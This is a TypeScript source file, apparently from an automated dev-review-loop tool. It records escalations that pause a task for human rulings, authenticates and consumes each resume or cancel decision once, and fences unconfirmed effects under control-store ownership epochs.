/** Writes the one question an escalation asks a person, under the escalation's own run id. */
function askPerson(record: EscalationRecord, reason: PauseReason, at: Date): void {
  writePersonAsked(
    {
      kind: personKindFor(reason),
      key: personQuestionKey(record.escalationId),
      why: reason,
      decision: PERSON_DECISION,
      howToAnswer: howToAnswerFor(reason, record.pr, record.detail),
      startTime: at
    },
    { task: record.task, runId: record.runId }
  )
}

/**
 * Records a waiting pause's question to a person once more, as a record of its own. It carries the stored record's
 * time, never the present one: a start later than the answered question's would read as still open after the one
 * answer. A record that says the run retries by itself asks nobody, since no answer would ever close the repeat.
 */
export function askPersonAgain(record: EscalationRecord): void {
  if (record.requestedDecision === RETRIES_BY_ITSELF_DECISION) return
  askPerson(record, record.reason as PauseReason, new Date(record.recordedAt))
}

/**
 * Asks about a held pause that asked nobody when it was raised and that no automatic retry will now go on from: a
 * restart of the run's process spent the last one while the pause waited, or the run is ending with nothing watching
 * it. Does nothing for any other pause, or for one already resolved.
 */
export function askAboutUnretriedPause(
  task: number,
  escalationId: string,
  deps: ControlStoreDeps = defaultControlStoreDeps(controlStoreRoot)
): void {
  const held = readEscalation(deps, task, escalationId)
  if (held.status !== 'ok' || held.value.requestedDecision !== RETRIES_BY_ITSELF_DECISION) return
  if (readResolution(deps, task, escalationId).status !== 'absent') return
  const acquired = acquireOwnership(deps, task, `dev-review-loop:${task}:escalation:${escalationId}`)
  if (!acquired.acquired) {
    throw new Error(
      `askAboutUnretriedPause: could not acquire a control-store epoch for task ${task} — epoch ${acquired.currentEpoch} is currently held by ${acquired.currentOwnerId ?? 'unknown'}`
    )
  }
  const reason = held.value.reason as PauseReason
  const { version: _version, kind: _kind, task: _task, ...facts } = held.value
  const record = writeEscalation(deps, task, acquired.epoch, {
    ...facts,
    requestedDecision: PAUSE_REASON_PROFILE[reason].nextActions[0] ?? 'resume or cancel'
  })
  askPerson(record, reason, new Date())
}

/**
 * The durable escalation record for `escalationId`, or `null` — never
 * thrown; a caller that needs to distinguish absent from corrupt reads
 * `readEscalation` from `@attalabs/process-vinaya` directly. Takes the id itself,
 * never `(round, head)` alone — a colliding
 * escalation can live at a disambiguating `-<n>` suffix, so a caller reads
 * `PauseState.escalationId` (falling back to `escalationIdFor(task, round,
 * head)` only for a `PauseState` written before that field existed).
 *
 * `deps` defaults to the real global control store but is overridable
 * because `task-tools/read.ts`'s own
 * `readEscalationPacket` takes an explicit, fixture-testable outbox `root`
 * and must never let ITS OWN reads reach past that root into this
 * machine's real `~/.vinaya/control-store/` regardless.
 */
export function readEscalationRecord(
  task: number,
  escalationId: string,
  deps: ControlStoreDeps = defaultControlStoreDeps(controlStoreRoot)
): EscalationRecord | null {
  const parsed = readEscalation(deps, task, escalationId)
  return parsed.status === 'ok' ? parsed.value : null
}

/**
 * True when a held pause's escalation carries a resolution consumed BEFORE the pause was raised (the escalation record
 * is rewritten by every raise, so its `recordedAt` is the latest one): the decision was spent by an earlier pause
 * under the same id, and it says nothing about this one.
 */
export function resolutionPredatesPause(escalation: EscalationRecord, resolution: ResolutionRecord): boolean {
  return Date.parse(resolution.consumedAt) < Date.parse(escalation.recordedAt)
}

/**
 * Moves a held pause whose named escalation was resolved before the pause was raised onto a new escalation instance,
 * so a cancel or a resume can act on it. The new escalation repeats the old one's facts under the next free id
 * (`writeEscalation`) and carries no resolution; the pause state names it. The spent resolution and the old
 * escalation record stay exactly as they were. Returns the new id, or null when the held escalation needs no move.
 */
export function reraiseSpentEscalation(
  root: string,
  held: PauseState,
  escalationId: string,
  deps: ControlStoreDeps = defaultControlStoreDeps(controlStoreRoot),
  /** For a pause with no record of its own: the ordinal its new record is raised under. */
  rulingOrdinal?: number
): string | null {
  const escalation = readEscalation(deps, held.task, escalationId)
  const resolution = readResolution(deps, held.task, escalationId)
  if (escalation.status !== 'ok' || resolution.status !== 'ok') return null
  // A pause with no record of its own stands under an earlier pause's id, whose record is older than that answer.
  const ownRecord = answersPause(held, resolution.value)
  if (ownRecord && !resolutionPredatesPause(escalation.value, resolution.value)) return null
  // Claimed before the pause is read, so the read and the replacement stand under one claim: a caller that claimed
  // earlier can no longer write under its own, and one that claims later refuses the write below.
  const acquired = acquireOwnership(deps, held.task, `dev-review-loop:${held.task}:escalation:${escalationId}`)
  if (!acquired.acquired) {
    throw new Error(
      `reraiseSpentEscalation: could not acquire a control-store epoch for task ${held.task} — epoch ${acquired.currentEpoch} is currently held by ${acquired.currentOwnerId ?? 'unknown'}`
    )
  }
  const current = readPauseState(root, held.task)
  if (
    current === null ||
    current.pausedAt !== held.pausedAt ||
    current.head !== held.head ||
    current.round !== held.round
  ) {
    throw new StaleEscalationError(held.task, escalationId, 'the held pause changed while its ruling was read')
  }
  // Another caller may have moved this pause while the ruling read was in flight. Claim that same new record.
  if (current.escalationId !== undefined && current.escalationId !== escalationId) return current.escalationId
  const { version: _version, kind: _kind, task: _task, ...facts } = escalation.value
  const record = writeEscalation(deps, held.task, acquired.epoch, {
    ...facts,
    // The earlier pause's record names its own facts; a pause with no record takes the held ones.
    ...(ownRecord
      ? {}
      : {
          reason: held.reason,
          detail: held.detail,
          pr: escalationPrOf(held),
          agent: held.agent ?? facts.agent,
          ...(rulingOrdinal === undefined ? {} : { rulingOrdinal })
        }),
    escalationId,
    recordedAt: new Date().toISOString()
  })
  writePauseState(root, { ...current, escalationId: record.escalationId })
  return record.escalationId
}

/**
 * Does a Principal ruling posted where this pause's own comment went
 * authenticate continuing past it? The ONE comparison `task_resume` makes,
 * shared so the start tool's ruled-pause disposition and `task_resume` can
 * never disagree about what a posted ruling authorizes — neither copies the
 * ordinal comparison, both call this.
 *
 * Two things must hold: a ruling must EXIST (`rulingCount > 0`), and its
 * ordinal must strictly POSTDATE the one this escalation was already raised
 * under (`EscalationRecord.rulingOrdinal`). A ruling that merely exists proves
 * only that SOME principal ruling stands on the pull request at some point in
 * its history — an older approval left over from a round already addressed
 * would satisfy a presence check forever after, authenticating a resume it
 * never spoke to. The strict `>` is the same inequality `compareManifest`'s own
 * `binding.rulingOrdinal` already checks for "a new ruling landed".
 */
export function rulingAuthenticatesResume(
  rulingCount: number,
  newestRulingOrdinal: number,
  escalationRulingOrdinal: number
): boolean {
  return rulingCount > 0 && newestRulingOrdinal > escalationRulingOrdinal
}

/** O2: a resolution attempt whose escalation record cannot be trusted — never written (this pause predates escalation-record adoption), or unparseable. Refused rather than guessed at: a `--resume`/`--cancel` with no durable escalation to bind against is not distinguishable from one targeting a superseded pause. */
export class StaleEscalationError extends Error {
  constructor(
    readonly task: number,
    readonly escalationId: string,
    readonly reason: string
  ) {
    super(`resolution refused — task ${task}'s escalation '${escalationId}' is stale: ${reason}`)
    this.name = 'StaleEscalationError'
  }
}

/** O2: a resolution naming a PR that does not match the escalation's own recorded PR. `attemptedPr` is `null` for a resolution against a pause that has no pull request at all — which matches only an escalation whose own `pr` is equally `null`, so a no-PR resolution can never be pointed at a real pull request's escalation, nor the reverse. */
export class WrongTargetResolutionError extends Error {
  constructor(
    readonly task: number,
    readonly escalationId: string,
    readonly escalationPr: number | null,
    readonly attemptedPr: number | null
  ) {
    super(
      `resolution refused — task ${task}'s escalation '${escalationId}' names PR ${escalationPr ?? '(none)'}, not PR ${attemptedPr ?? '(none)'}`
    )
    this.name = 'WrongTargetResolutionError'
  }
}

/** O2: a resolution attempt against an escalation that already has a consumed resolution — the storage-level guarantee `consumeResolutionOnce` provides, surfaced here as a named refusal. */
export class ReplayedResolutionError extends Error {
  constructor(
    readonly task: number,
    readonly escalationId: string,
    readonly existing: ResolutionRecord | null,
    readonly raced = false
  ) {
    super(
      `resolution refused — task ${task}'s escalation '${escalationId}' already has a consumed resolution (decision: ${existing?.decision ?? 'unknown'}, by ${existing?.authenticatedBy ?? 'unknown'}, at ${existing?.consumedAt ?? 'an unknown time'}) — the resume already happened; replay refused`
    )
    this.name = 'ReplayedResolutionError'
  }
}

/** The resolution port also accepts synchronous control-store substitutes. */
export type ResolveEscalation = (
  ...args: Parameters<typeof resolveEscalation>
) => ResolveEscalationResult | Promise<ResolveEscalationResult>

export type ResolveEscalationResult = {
  escalation: EscalationRecord
  resolution: ResolutionRecord
  epoch: number
}

/**
 * O2's single entry point for consuming an authenticated resolution:
 * validates wrong-target (the escalation's own recorded PR must match
 * `expectedPr`) and staleness (the escalation record must actually exist)
 * BEFORE ever attempting consumption, then claims the resolution exclusively
 * (`consumeResolutionOnce`) and appends the SAME epoch's `paused` →
 * `resumed`/`cancelled` transition — the second record and second
 * transition the sizing note above names. Throws one of
 * `StaleEscalationError`/`WrongTargetResolutionError`/
 * `ReplayedResolutionError` on any of the three refusal conditions O2
 * requires; a caller that wants a non-throwing form wraps this itself.
 * Once this call's own resolution is recorded it returns that resolution: a
 * transition refused afterwards as stale is reported on stderr, not thrown.
 *
 * `expectedPr` is `null` for a pause recorded before any pull request existed
 * — the wrong-target check below is an equality against the escalation's own
 * `pr`, so `null` matches exactly the escalations that genuinely have none.
 *
 * `storeDeps` defaults to the real global control store but is overridable,
 * the same reason `readEscalationRecord` above takes it: `task-tools/resume.ts`
 * consumes a no-PR resolution itself and must do so against the SAME
 * fixture-testable control-store root its other reads already use, never past
 * it into this machine's real `~/.vinaya/control-store/`.
 */
export async function resolveEscalation(
  task: number,
  escalationId: string,
  expectedPr: number | null,
  decision: 'resume' | 'cancel',
  authenticatedBy: string,
  authenticatedFrom: string,
  storeDeps: ControlStoreDeps = defaultControlStoreDeps(controlStoreRoot),
  readBoundRuling: (
    ...args: Parameters<typeof rulingNamesEscalation>
  ) => boolean | Promise<boolean> = rulingNamesEscalation
): Promise<ResolveEscalationResult> {
  const deps = storeDeps
  const checkClaim = (raced = false) => {
    const escalation = readEscalation(deps, task, escalationId)
    if (escalation.status !== 'ok') {
      throw new StaleEscalationError(
        task,
        escalationId,
        escalation.status === 'absent' ? 'no escalation record was ever written for it' : escalation.reason
      )
    }
    if (escalation.value.pr !== expectedPr) {
      throw new WrongTargetResolutionError(task, escalationId, escalation.value.pr, expectedPr)
    }
    const alreadyResolved = readResolution(deps, task, escalationId)
    if (alreadyResolved.status === 'ok') {
      throw new ReplayedResolutionError(task, escalationId, alreadyResolved.value, raced)
    }
    return escalation.value
  }
  const needsBinding = (record: EscalationRecord) =>
    record.requestedDecision === RATE_LIMIT_DECISION && authenticatedBy !== 'driver-self'
  let escalation = checkClaim()
  if (needsBinding(escalation)) {
    const bound = await readBoundRuling(authenticatedFrom, authenticatedBy, task, expectedPr, escalationId)
    // A concurrent claimant can finish while the tracker answers. Recheck before taking ownership.
    escalation = checkClaim(true)
    if (!bound) {
      throw new StaleEscalationError(task, escalationId, 'the ruling does not name this rate-limit escalation')
    }
  }
  const automaticRateLimit = escalation.requestedDecision === RATE_LIMIT_DECISION
  const acquired = acquireOwnership(deps, task, `dev-review-loop:${task}:resolution:${escalationId}`)
  if (!acquired.acquired) {
    throw new Error(
      `resolveEscalation: could not acquire a control-store epoch for task ${task} — epoch ${acquired.currentEpoch} is currently held by ${acquired.currentOwnerId ?? 'unknown'}`
    )
  }
  const now = new Date().toISOString()
  const outcome = consumeResolutionOnce(deps, task, acquired.epoch, {
    escalationId,
    decision,
    authenticatedBy,
    authenticatedFrom,
    consumedAt: now
  })
  if (outcome.outcome === 'already-consumed') {
    throw new ReplayedResolutionError(task, escalationId, outcome.record, true)
  }
  // The resolution above is this call's own and is on disk, so the claim stands from here on. A newer ownership
  // number taken by another claimant between that record and this transition refuses the transition as stale; the
  // refusal is reported and the result still returned, since the decision it would describe is already recorded.
  try {
    appendTransition(deps, task, acquired.epoch, {
      from: 'paused',
      to: decision === 'resume' ? 'resumed' : 'cancelled',
      detail: authenticatedFrom,
      at: now
    })
  } catch (err) {
    if (!(err instanceof StaleEpochWriteError)) throw err
    printDriverLockLine(
      `task ${task}'s ${decision} resolution for escalation '${escalationId}' is recorded, but its transition was refused — ${err.message}; continuing`
    )
  }
  // An answer only for an actual resolution — a
  // cancellation ends the escalation without anyone ruling on it, a
  // different outcome the Log does not record as an answer. Reached at most once per
  // escalation: `consumeResolutionOnce` above already refused a replay of an
  // already-consumed decision (`ReplayedResolutionError`, thrown before this
  // point), and the pre-check earlier in this function refuses one racing in
  // ahead of that.
  const askedNobody = escalation.requestedDecision === RETRIES_BY_ITSELF_DECISION
  if (decision === 'resume' && !automaticRateLimit && !askedNobody && pauseAsksPerson(escalation.reason)) {
    writePersonAnswered(
      {
        kind: personKindFor(escalation.reason),
        spanId: spanIdFor(escalation.runId, personQuestionKey(escalationId)),
        why: escalation.reason,
        decision: PERSON_DECISION,
        answer: outcome.record.decision,
        by: outcome.record.authenticatedBy
      },
      { task, runId: escalation.runId }
    )
  }
  return { escalation: escalation, resolution: outcome.record, epoch: acquired.epoch }
}

/** The durable resolution record for `(task, escalationId)`, or `null` — never thrown. */
export function readResolutionRecord(
  task: number,
  escalationId: string,
  deps: ControlStoreDeps = defaultControlStoreDeps(controlStoreRoot)
): ResolutionRecord | null {
  const parsed = readResolution(deps, task, escalationId)
  return parsed.status === 'ok' ? parsed.value : null
}

/** Bounds the re-acquire-and-retry loop below — a genuine collision resolves in one or two attempts; this exists so a pathological repeated race fails loudly rather than spinning forever. */
const MAX_FENCE_REACQUIRE_ATTEMPTS = 5

/**
 * Fences the started effects of a task whose pause was recorded as cancelled, under `epoch` — the one the cancel's
 * own `resolveEscalation` returned — or, when that call's answer was lost and only the recorded resolution is left,
 * under an ownership epoch taken here. With no started effect nothing is written.
 */
export function fenceCancelledEffects(
  task: number,
  epoch: number | null,
  deps: ControlStoreDeps = defaultControlStoreDeps(controlStoreRoot)
): string[] {
  if (listStartedEffectKeys(deps, task).length === 0) return []
  if (epoch !== null) return fenceStartedEffectsAsUncertain(task, epoch, deps)
  const acquired = acquireOwnership(deps, task, `dev-review-loop:${task}:cancel-fence`)
  if (!acquired.acquired) {
    throw new Error(
      `fenceCancelledEffects: could not acquire a control-store epoch for task ${task} — epoch ${acquired.currentEpoch} is currently held by ${acquired.currentOwnerId ?? 'unknown'}`
    )
  }
  return fenceStartedEffectsAsUncertain(task, acquired.epoch, deps)
}

/**
 * O3's "unresolved effects remain explicitly uncertain": every effect
 * record for `task` still `'started'` — a write that was recorded as
 * attempted but never confirmed — is advanced to `'uncertain'`, fenced by
 * the epoch the caller names (`resolveEscalation`'s cancel path). Because
 * that epoch is current the moment this starts, any OTHER process still
 * trying to complete one of these writes under its own, now-stale epoch is
 * refused by `StaleEpochWriteError` at the moment IT tries — a late result
 * is fenced by the epoch mismatch itself, not by this function racing it.
 * Best-effort per key otherwise: a key that no longer reads `'started'` by
 * the time this runs is simply skipped, never an error.
 *
 * **This call's OWN writes can still lose a narrower race.** `resolveEscalation`
 * checks the durable resolution record BEFORE ever calling
 * `acquireOwnership`, so an ordinary replay of an ALREADY-consumed decision
 * never bumps the epoch at all. What remains is the genuinely concurrent
 * case — two FIRST attempts racing past that check before either has
 * written a resolution — where a concurrent `--cancel` can still bump the
 * task's shared epoch AFTER this (the genuinely winning) call already
 * committed to fencing under the epoch it was handed, even though that
 * other call is itself refused moments later at `consumeResolutionOnce`.
 * Left unguarded, the very next `markEffectUncertain` here would throw
 * `StaleEpochWriteError` uncaught, aborting a LEGITIMATE cancel before every
 * started effect is fenced and before the caller's own cancellation completes.
 * Since this function's own cancellation intent is already durably recorded
 * (the resolution was consumed before this ever runs), racing in and
 * re-claiming a fresh epoch to finish the fencing under is always safe and
 * correct — never a reason to leave an effect ambiguously `'started'`
 * forever.
 */
export function fenceStartedEffectsAsUncertain(
  task: number,
  epoch: number,
  deps: ControlStoreDeps = defaultControlStoreDeps(controlStoreRoot)
): string[] {
  const fenced: string[] = []
  let currentEpoch = epoch
  for (let attempt = 0; attempt <= MAX_FENCE_REACQUIRE_ATTEMPTS; attempt++) {
    let racedAway = false
    for (const key of listStartedEffectKeys(deps, task)) {
      if (fenced.includes(key)) continue
      try {
        if (markEffectUncertain(deps, task, currentEpoch, key)) fenced.push(key)
      } catch (err) {
        if (!(err instanceof StaleEpochWriteError)) throw err
        racedAway = true
        break
      }
    }
    if (!racedAway) return fenced
    if (attempt === MAX_FENCE_REACQUIRE_ATTEMPTS) {
      throw new Error(
        `fenceStartedEffectsAsUncertain: task ${task}'s control-store epoch kept moving out from under this cancel after ${MAX_FENCE_REACQUIRE_ATTEMPTS} re-acquire attempts — some effect(s) may remain ambiguously 'started'`
      )
    }
    const acquired = acquireOwnership(deps, task, `dev-review-loop:${task}:cancel-fence-retry`)
    if (!acquired.acquired) {
      throw new Error(
        `fenceStartedEffectsAsUncertain: could not re-acquire a control-store epoch for task ${task} after a race — epoch ${acquired.currentEpoch} is currently held by ${acquired.currentOwnerId ?? 'unknown'}`
      )
    }
    currentEpoch = acquired.epoch
  }
  return fenced
}
